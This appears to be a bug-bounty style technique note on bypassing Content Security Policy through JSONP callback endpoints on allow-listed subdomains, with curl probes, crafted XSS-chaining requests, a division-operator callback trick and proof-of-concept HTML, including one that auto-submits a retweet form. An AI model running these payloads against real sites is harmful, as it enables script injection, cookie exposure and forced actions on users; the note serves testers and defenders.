# JSONP Endpoint CSP Bypass via Whitelisted Domains

## Overview

CSP `script-src` whitelisting broad domain patterns vulnerable when any endpoint on whitelisted domain reflects user input w/ `Content-Type: application/javascript`. Two variants:
- **Variant 1**: Classic JSONP callback reflection — inject `<script src>` to callback endpoint on whitelisted domain.
- **Variant 2**: JSONP callback slash injection — exploit lenient callback validation permitting `/` + DOM-element id-based global refs → invoke arbitrary functions through JS division operator evaluation.

**Severity**: P2

---

## Indicators of Vulnerability

- CSP `script-src` contains wildcards (`https://*.target.example.com`)
- JSONP/callback endpoint on whitelisted domain (params: `callback`, `cb`, `jsonp`, `tpm_cb`, `_callback`, `fn`)
- Endpoint responds `Content-Type: application/javascript`, reflects callback verbatim
- HTML injection point allowing `<script>` tags
- CSP doesn't use `strict-dynamic` or nonce/hash

---

## Variant 1: Basic JSONP Callback Reflection

```bash
# ID whitelisted domains
curl -sI "https://target.example.com/page" | grep -i content-security-policy

# Probe each for JSONP
curl -sI "https://analytics.target.example.com/tpm?tpm_cb=test"
# Expected: Content-Type: application/javascript
```

```http
GET /tpm?tpm_cb=alert(document.domain) HTTP/1.1
Host: analytics.target.example.com
```

```http
HTTP/1.1 200 OK
Content-Type: application/javascript

alert(document.domain)(...)
```

**Chain XSS w/ CSP bypass:**
```http
GET /jobs-search.html?location=1"><script%20src%3D//analytics.target.example.com/tpm%3Ftpm_cb%3Dalert(document.domain)>// HTTP/1.1
Host: careers.target.example.com
```

---

## Variant 2: JSONP Callback Slash Injection / Property Chain

When endpoint validates required callback prefix but permits `/`:

**Why this works — JS evaluation order:**

```js
// JSONP response body:
/**/__twttr/alert({"status": 200});

// JS parses as:
(/**/) (__twttr / alert({"status":200}))
// Division: window.__twttr (DOM element → NaN) / alert(data) — alert() called as side effect
```

**Exploit chain:**

1. Discover JSONP w/ prefix-enforced callback
2. Plant named DOM element w/ `id=__twttr` → sets `window.__twttr`
3. Craft callback as `__twttr/targetFunction`

```html
<iframe id=__twttr src=/intent/retweet?tweet_id=TARGET_TWEET_ID></iframe>
<script src="https://cdn.target.example.com/timeline/profile?callback=__twttr/frames[0].retweet_btn_form.submit;user_id=12"></script>
```

```bash
# Test path traversal
curl -s "https://syndication.target.example.com/timeline/profile?callback=__prefix/alert;user_id=1"
# Response: /**/__prefix/alert({...}); — unescaped slashes = injectable
```

---

## PoC

```html
<!-- Variant 1 -->
<script src="https://analytics.target.example.com/tpm?tpm_cb=alert(document.cookie)"></script>

<!-- Variant 2 -->
<iframe id=__twttr src=/intent/retweet?tweet_id=1></iframe>
<script src="https://cdn.target.example.com/timeline/profile?callback=__twttr/alert;user_id=1"></script>
```

---

## Key Takeaways

- `script-src` wildcard `*.target.example.com` only as secure as least-safe endpoint on any matching subdomain.
- JSONP reflecting callback w/ `Content-Type: application/javascript` = script-injection sink.
- Callback filters permitting `/` or operator chars bypassable via JS division-operator eval order + DOM element id-based globals.
- `strict-dynamic` and nonce/hash CSP not vulnerable; wildcard domain allowlisting = prereq.
